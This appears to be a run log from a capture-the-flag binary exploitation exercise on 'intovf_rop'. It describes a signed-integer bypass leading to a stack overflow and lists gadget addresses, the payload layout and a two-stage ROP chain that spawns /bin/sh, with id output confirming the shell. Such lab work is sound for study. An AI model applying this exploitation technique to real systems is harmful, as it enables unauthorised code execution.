# Run Log - intovf_rop

- started_at: 1797384377.765182659
- shell_at: 1797384450.095732385 (from `date +%s.%N` executed in the obtained `/bin/sh`)
- id output: `uid=1000(r1muru) gid=1000(r1muru) groups=1000(r1muru),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),100(users),106(docker)`

## Steps / Values Used

1. Recorded start timestamp with `date +%s.%N` into `start_time.txt`.
2. Triaged `./intovf_rop` with `file`, `readelf`, `nm`, `strings`, and `objdump`:
   - 32-bit i386, statically linked, non-PIE (ET_EXEC), NX stack (`GNU_STACK` RW).
   - `main` calls `vuln` at `0x08049965`.
   - `vuln`: `scanf("%d", &n)` at `[ebp-0x4c]`; signed check `if (n <= 0x40)` then `read(0, buf, n)` into `[ebp-0x48]`.
   - Sending `-1` passes the signed `jle` check and becomes a huge unsigned size in `read()`, causing stack overflow.
3. Determined overflow layout: buffer at `[ebp-0x48]`, saved EBP at offset `0x48`, return address at offset `0x4c`.
4. Found ROP gadgets with `ROPgadget` and verified with `objdump`:
   - `pop ebx; ret` = `0x0804901e`
   - `pop ecx; add al, 0xf6; ret` = `0x08061a83`
   - `pop edx; or dh, dh; ret` = `0x080611a7`
   - `pop eax; ret` = `0x08054964`
   - `pop edi; pop esi; pop ebx; ret` = `0x0809b0db`
   - `int 0x80` = `0x08049f22`
   - `__libc_read` = `0x080691c0`
   - writable `.bss` target = `0x08106c00`
5. Built two-stage ROP chain:
   - Stage 1 overflow triggers `read(0, 0x08106c00, 0x10)`, then sets `ebx=BSS`, `ecx=0`, `edx=0`, `eax=11` and calls `int 0x80` (`execve`).
   - Stage 2 sends `/bin/sh\x00` into `.bss`.
6. Confirmed real shell by sending `echo READY; date +%s.%N`, then ran `id` and captured its exact output.
7. Final reproducible exploit is in `exploit.py`; running `python3 exploit.py` prints the shell timestamp and `uid=...` line.

## Failed Attempts / Corrections

- First `exploit.py` run failed with `BrokenPipeError` when sending stage 2. Cause: payload accidentally included two EBP placeholder dwords (`b"A"*0x48 + p32(A) + p32(A) + chain`), placing `0x41414141` in the return address slot. Fixed to `b"A"*0x48 + p32(0x41414141) + chain` so the chain starts exactly at offset `0x4c`.
- Initial `ROPgadget`/pwntools search did not find clean `pop ecx; ret` or `pop edx; ret` gadgets; used gadgets with harmless side effects (`pop ecx; add al, 0xf6; ret`, `pop edx; or dh, dh; ret`) and placed `pop eax; ret` after them so EAX is set correctly.
- `checksec` produced no output (apparently unavailable); security properties were inferred directly from `readelf` and disassembly.
